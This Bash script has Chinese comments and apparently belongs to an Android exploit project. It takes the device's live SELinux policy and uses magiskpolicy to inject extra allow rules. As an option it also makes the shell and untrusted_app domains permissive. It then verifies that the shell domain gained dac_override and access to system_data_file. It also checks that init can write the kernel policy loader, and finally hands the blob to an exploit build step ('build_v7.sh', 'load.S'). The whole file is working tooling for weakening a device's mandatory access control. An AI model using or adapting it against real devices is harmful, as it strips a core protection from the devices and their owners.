#!/usr/bin/env bash
# 给 v7 造一份"改动过的 SELinux 策略"blob。
#
#   用法: ./tools/mkpolicy.sh <base_policy> <out_blob> [--permissive] [--dry-run]
#
#   base_policy : 当前**生效**的策略。优先 /sys/fs/selinux/policy 的 dump：
#                   adb shell 'dd if=/sys/fs/selinux/policy bs=65536' > live_policy
#                 退而求其次用固件里的 precompiled_sepolicy —— 但注意 init 只有在
#                 precompiled 的哈希与 plat+vendor+mapping 编译结果一致时才会用它，
#                 否则它加载的是 secilc 现编的那份，base 用错 = write 返回 EINVAL/-EAGAIN。
#                 先跑 --dry-run 看两边大小是否一致。
#   out_blob    : 产物，之后：  adb push <out_blob> /data/local/tmp/np
#   --permissive: 直接 permissive shell / untrusted_app（省事但动静大，研究机可用）
#
# 依赖：magiskpolicy（Magisk 源码 native 目录，host 构建：make –C native magiskpolicy）
#       或 sepolicy-inject（旧策略版本可用；本项目没在它上面验证过）
set -euo pipefail

BASE="${1:-}"; OUT="${2:-}"; shift 2 2>/dev/null || true
PERM=0; DRY=0
for a in "$@"; do case "$a" in --permissive) PERM=1;; --dry-run) DRY=1;; esac; done
[ -n "$BASE" ] && [ -n "$OUT" ] || { echo "用法: $0 <base_policy> <out_blob> [--permissive] [--dry-run]"; exit 1; }
[ -f "$BASE" ] || { echo "找不到 $BASE"; exit 1; }

MP="${MAGISKPOLICY:-$(command -v magiskpolicy || echo ./magiskpolicy)}"
RULES="$(dirname "$0")/policy.rules"
command -v sesearch >/dev/null && HAVE_SESEARCH=1 || HAVE_SESEARCH=0

# 1) 把 policy.rules 展开成命令行语句
ARGS=()
while read -r src tgt cls perms; do
  case "$src" in ''|'#'*) continue;; esac
  perms="${perms#[}"; perms="${perms%]}"
  ARGS+=("allow" "$src" "$tgt" "$cls" $perms)
done < "$RULES"
[ "$PERM" = 1 ] && ARGS+=("permissive" "shell" "permissive" "untrusted_app")

echo "[i] base = $BASE ($(stat -c%s "$BASE") bytes)"
echo "[i] 规则条数 = $(( ${#ARGS[@]} / 5 ))"
if [ "$DRY" = 1 ]; then
  printf '    %s\n' "${ARGS[@]}" | paste -sd' ' - | fold -w 120
  echo "[dry-run] 不写文件。请核对 base 与 /sys/fs/selinux/policy 的大小是否一致。"
  exit 0
fi

# 2) 注入
"$MP" --f "$BASE" --out "$OUT" "${ARGS[@]}"
echo "[+] 写出 $OUT ($(stat -c%s "$OUT") bytes)"

# 3) 自检：sesearch 能查到我们加的边，才算成功
if [ "$HAVE_SESEARCH" = 1 ]; then
  echo "[i] 校验:"
  sesearch -A -s shell -t system_data_file -c dir "$OUT" | head -3 || { echo "!! 规则没进去"; exit 1; }
  sesearch -A -s shell -c capability2 "$OUT" | grep -m1 dac_override || { echo "!! dac_override 没进去"; exit 1; }
  # init 侧的两条前提（这条命中，v7 才有意义）
  echo "[i] 前提检查（决定 v7 是否成立）:"
  sesearch -A -s init -t kernel -c security "$BASE" || echo "    !! base 里 init 无 kernel:security 权限 -> 回 docs/LOADPOLICY.md §2"
  sesearch -A -s init -t selinuxfs -c file "$BASE" || echo "    !! init 无 selinuxfs:file write -> 写不了 /sys/fs/selinux/load"
fi

# 4) 直接给出 build_v7.sh 要用的长度值
SZ=$(stat -c%s "$OUT")
printf '[+] blob 长度 = %d (0x%x)\n' "$SZ" "$SZ"
printf '    下一步: ./exploit/build_v7.sh --blob %s   # 会自动把 POL_LO/POL_HI 填进 load.S\n' "$OUT"
printf '    然后: adb push %s /data/local/tmp/np\n' "$OUT"
